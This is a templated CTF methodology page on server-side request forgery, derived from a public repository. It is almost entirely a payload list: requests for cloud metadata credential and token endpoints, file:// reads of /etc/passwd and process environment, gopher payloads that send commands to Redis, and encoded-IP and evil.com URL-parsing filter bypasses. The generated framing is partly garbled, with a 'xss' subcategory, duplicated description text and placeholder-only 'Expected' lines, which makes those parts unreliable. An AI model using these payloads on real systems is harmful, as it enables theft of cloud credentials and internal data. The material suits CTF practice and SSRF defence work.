# Server-Side Request Forgery (SSRF)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9461159263017F68`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: web/ssrf/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/ssrf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Test for URL parameter manipulation first Try internal IPs: 127.0.0.1, localhost, 0.0.0.0 Check cloud metadata endpoints immediately Look for URL schemes: file://, gopher://, dict://

## Concept

Test for URL parameter manipulation first Try internal IPs: 127.0.0.1, localhost, 0.0.0.0 Check cloud metadata endpoints immediately Look for URL schemes: file://, gopher://, dict://

## Objective

Reproduce the documented solution for Server-Side Request Forgery (SSRF) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Localhost variants
- Internal networks
- AWS
- GCP

## Tools

burpsuite, file

## Phases

### analysis: Localhost variants

Perform the documented Localhost variants step.

Documented artifact:
http://127.0.0.1/admin
http://localhost/admin
http://0.0.0.0/admin
http://[::1]/admin
http://127.1/admin
http://127.0.1/admin

### analysis: Internal networks

Perform the documented Internal networks step.

**Expected:** http://{target_ip}/
http://{target_ip}/
http://{target_ip}/

### analysis: AWS

Perform the documented AWS step.

Documented artifact:
http://{target_ip}/latest/meta-data/
http://{target_ip}/latest/meta-data/iam/security-credentials/
http://{target_ip}/latest/user-data/
http://{target_ip}/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance

### analysis: GCP

Perform the documented GCP step.

Documented artifact:
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Requires header: Metadata-Flavor: Google

### analysis: Azure

Perform the documented Azure step.

Documented artifact:
http://{target_ip}/metadata/instance?api-version=2021-02-01
http://{target_ip}/metadata/identity/oauth2/token?api-version=2018-02-01

# Requires header: Metadata: true

### analysis: DigitalOcean

Perform the documented DigitalOcean step.

**Expected:** http://{target_ip}/metadata/v1/

### analysis: File protocol

Perform the documented File protocol step.

```bash
file:///etc/passwd
file:///c:/windows/win.ini
file:///proc/self/environ
```

### analysis: Gopher protocol

Perform the documented Gopher protocol step.

Documented artifact:
# Redis command injection
gopher://127.0.0.1:6379/_INFO
gopher://127.0.0.1:6379/_SET%20key%20value

# HTTP request via gopher
gopher://127.0.0.1:80/_GET%20/%20HTTP/1.0%0d%0a%0d%0a

### analysis: Dict protocol

Perform the documented Dict protocol step.

**Expected:** dict://127.0.0.1:11211/stats

### analysis: IP encoding

Perform the documented IP encoding step.

Documented artifact:
# Decimal
http://2130706433/  # = 127.0.0.1

# Hex
http://0x7f000001/  # = 127.0.0.1

# Octal
http://0177.0.0.1/

# Mixed
http://127.0.1/
http://0x7f.0.0.1/

### analysis: DNS rebinding

Perform the documented DNS rebinding step.

Documented artifact:
# Use a domain that resolves to internal IP
http://spoofed.burpcollaborator.net/
http://localtest.me/  # Resolves to 127.0.0.1
http://127.0.0.1.nip.io/

### analysis: URL parsing

Perform the documented URL parsing step.

Documented artifact:
# @ bypass
http://evil.com@127.0.0.1/

# Fragment bypass
http://127.0.0.1#@evil.com/

# URL encoding
http://127.0.0.1%00.evil.com/
http://127.0.0.1%2523@evil.com/

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `web/ssrf/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/ssrf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
